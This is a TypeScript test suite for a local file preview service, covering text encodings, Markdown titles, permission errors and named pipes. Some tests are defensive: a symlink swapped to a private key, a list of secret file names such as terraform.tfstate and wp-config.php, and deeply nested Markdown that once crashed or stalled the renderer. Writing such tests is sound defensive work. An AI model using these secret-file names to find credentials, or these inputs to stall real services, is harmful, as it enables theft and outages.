test('a single file shown alone stays itself: swapped for a link to a key, it is not served', async () => {
  const lone = path.join(work, 'lone.html');
  fs.writeFileSync(lone, '<p>lone</p>');
  const url = pv.localBrowserUrlFor(task, 'lone.html', [work]);
  assert.equal((await get(url)).status, 200);
  fs.mkdirSync(path.join(work, 'keys'), { recursive: true });
  fs.writeFileSync(path.join(work, 'keys/id_ed25519'), 'PRIVATE');
  fs.rmSync(lone);
  fs.symlinkSync(path.join(work, 'keys/id_ed25519'), lone);
  assert.equal((await get(url)).status, 404);
});

test('more secret names; ordinary design files pass', () => {
  for (const n of ['terraform.tfstate', 'prod.tfvars', 'service-account-prod.json', 'wp-config.php', 'app.sqlite3', 'backup.gpg', 'vpn.ovpn', 'id_rsa.pub'])
    assert.ok(pv.secretName(n), n);
  for (const n of ['design-tokens.json', 'tokens.css', 'report.json']) assert.ok(!pv.secretName(n), n);
});

test('fileTarget: path, file:// and a bare absolute path are files; web and Dreamshift addresses are not', async () => {
  const { fileTarget } = await import('./localbrowser.ts');
  assert.equal(fileTarget(undefined, '/x/a.html'), '/x/a.html');
  assert.equal(fileTarget('https://example.com', '/x/a.html'), '/x/a.html');
  assert.equal(fileTarget('file:///x/a.html'), 'file:///x/a.html');
  assert.equal(fileTarget('/home/alice/out/report.html'), '/home/alice/out/report.html');
  assert.equal(fileTarget('/local-browser/abc/index.html'), undefined);
  assert.equal(fileTarget('//example.com/a'), undefined);
  assert.equal(fileTarget('http://localhost:5173'), undefined);
  assert.equal(fileTarget('https://host.example.com:8443'), undefined);
  assert.equal(fileTarget(undefined), undefined);
});

test('a Markdown file saved with a UTF-8 byte order mark shows its first heading as a heading, and as the title', async () => {
  fs.writeFileSync(path.join(work, 'site/bom.md'), Buffer.concat([Buffer.from([0xef, 0xbb, 0xbf]), Buffer.from('# Grüße\n\nText\n')]));
  const { body } = await get(pv.localBrowserUrlFor(task, 'site/bom.md'));
  assert.match(body, /<h1[^>]*>Grüße<\/h1>/);
  assert.match(body, /<title>Grüße<\/title>/);
  assert.doesNotMatch(body, /\uFEFF/);
});

test('a Markdown page is titled by its first heading, never by a # comment in a code block; without one, by its name', () => {
  const title = (md: string) => /<title>([^<]*)<\/title>/.exec(pv.markdownPage('notes.md', md, ''))?.[1];
  assert.equal(title('Intro.\n\n```python\n# load the data\nimport csv\n```\n\n# Sales report\n'), 'Sales report');
  assert.equal(title('Sales report\n============\n'), 'Sales report');
  assert.equal(title('## Steps\n\n```bash\n# install the tools\npnpm install\n```\n'), 'notes.md');
});

test('a UTF-16 text file reads as text, as a UTF-16 CSV does (what Windows PowerShell writes for >) (#4715)', async () => {
  fs.writeFileSync(path.join(work, 'site/files.txt'), Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from('Grüße aus Köln\r\n', 'utf16le')]));
  const { body } = await get(pv.localBrowserUrlFor(task, 'site/files.txt'));
  assert.match(body, /<pre>Grüße aus Köln\r?\n/);
});

test('a text or Markdown file from an old Windows editor (Windows-1252) shows its umlauts and € (web/csvtext.ts)', async () => {
  fs.writeFileSync(path.join(work, 'site/ansi.txt'), Buffer.from([0x4b, 0xf6, 0x6c, 0x6e, 0x20, 0x80, 0x35, 0x0d, 0x0a])); // "Köln €5"
  assert.match((await get(pv.localBrowserUrlFor(task, 'site/ansi.txt'))).body, /<pre>Köln €5\r?\n/);
  fs.writeFileSync(path.join(work, 'site/ansi.md'), Buffer.from([0x23, 0x20, 0x47, 0x72, 0xfc, 0xdf, 0x65, 0x0a])); // "# Grüße"
  assert.match((await get(pv.localBrowserUrlFor(task, 'site/ansi.md'))).body, /<h1[^>]*>Grüße<\/h1>/);
});

test('unreadable parent folders or files report a permission error instead of "does not exist"', (t) => {
  if (process.platform === 'win32' || (typeof process.getuid === 'function' && process.getuid() === 0)) {
    t.skip('chmod 000 does not trigger EACCES on Windows or as root');
    return;
  }
  const privDir = path.join(work, 'private-dir');
  const nestedFile = path.join(privDir, 'preview.html');
  fs.mkdirSync(privDir, { recursive: true });
  fs.writeFileSync(nestedFile, '<p>secret</p>');
  const unreadableFile = path.join(work, 'site/unreadable.html');
  fs.writeFileSync(unreadableFile, '<p>locked</p>');
  try {
    fs.chmodSync(privDir, 0o000);
    assert.throws(() => pv.localBrowserUrlFor(task, nestedFile), /not readable by the Dreamshift service.*0700/);
    fs.chmodSync(unreadableFile, 0o000);
    assert.throws(() => pv.localBrowserUrlFor(task, unreadableFile), /not readable by the Dreamshift service.*chmod/);
  } finally {
    fs.chmodSync(privDir, 0o700);
    fs.chmodSync(unreadableFile, 0o644);
  }
});

test('a named pipe (FIFO) is refused at once and never holds up the service', { skip: process.platform === 'win32' ? 'no named pipes' : false }, async () => {
  const fifo = path.join(work, 'site/pipe.txt');
  execFileSync('mkfifo', [fifo]);
  // Without O_NONBLOCK the open waits for a writer, and the whole service with it: this writer comes after 3 s and
  // ends the wait, so the test measures it instead of hanging.
  const writer = spawn('sh', ['-c', 'sleep 3; : > "$0"', fifo], { stdio: 'ignore' });
  try {
    const t0 = Date.now();
    const r = await get(pv.localBrowserUrlFor(task, 'site/pipe.txt'));
    assert.equal(r.status, 404);
    assert.ok(Date.now() - t0 < 2_000, `took ${Date.now() - t0} ms`);
  } finally {
    writer.kill('SIGKILL');
    fs.rmSync(fifo, { force: true });
  }
});

test('Markdown marked cannot handle in time (deep nesting, a huge paragraph in a list) shows as text; the service stays up', async () => {
  const timed = (md: string) => {
    const t0 = Date.now();
    const out = pv.markdownPage('deep.md', md, '');
    return { out, ms: Date.now() - t0 };
  };
  // Thousands of nested quotes overflowed marked's stack (a RangeError that ended the service).
  const quotes = timed('>'.repeat(5000) + ' deep');
  assert.match(quotes.out, /<pre>&gt;&gt;&gt;/);
  // 1,000 nested list items stalled it for most of a minute; one list paragraph of many lines for seconds.
  const nested = timed(Array.from({ length: 1000 }, (_, i) => `${' '.repeat(2 * i)}- item`).join('\n'));
  assert.match(nested.out, /<pre>- item/);
  assert.ok(nested.ms < 1_000, `nested list took ${nested.ms} ms`);
  const long = timed('- item\n' + '  more text\n'.repeat(20_000));
  assert.match(long.out, /<pre>- item/);
  assert.ok(long.ms < 1_000, `long list paragraph took ${long.ms} ms`);
  // Over HTTP too: the page answers as text, and the next request is served.
  fs.writeFileSync(path.join(work, 'site/deep.md'), '>'.repeat(5000) + ' deep\n');
  const r = await get(pv.localBrowserUrlFor(task, 'site/deep.md'));
  assert.equal(r.status, 200);
  assert.match(r.body, /<pre>&gt;/);
  assert.equal((await get(pv.localBrowserUrlFor(task, 'site/notes.md'))).status, 200);
});

test('ordinary Markdown is not held back by the guard: nested lists, quotes, long lists, Windows line ends', () => {
  const doc = [
    '# Plan',
    '',
    '- one',
    '  - two',
    '    - three',
    '      1. four',
    '         paragraph in four',
    '',
    '> quoted',
    '> > twice',
    '',
    '```ts',
    `${' '.repeat(60)}const deep = 1;`,
    '```',
  ].join('\n');
  assert.equal(pv.markdownTooHeavy(doc), false);
  assert.match(pv.markdownPage('plan.md', doc, ''), /<li>three/);
  assert.equal(pv.markdownTooHeavy('- item\r\n  more\r\n\r\n'.repeat(50_000)), false);
  assert.equal(pv.markdownTooHeavy('- an item of a long list\n'.repeat(80_000)), false);
  assert.equal(pv.markdownTooHeavy('A long paragraph line.\n'.repeat(80_000)), false);
  assert.equal(pv.markdownTooHeavy(`${'  '.repeat(40)}- x`), true);
  assert.equal(pv.markdownTooHeavy(`${'  '.repeat(30)}- x`), false);
});
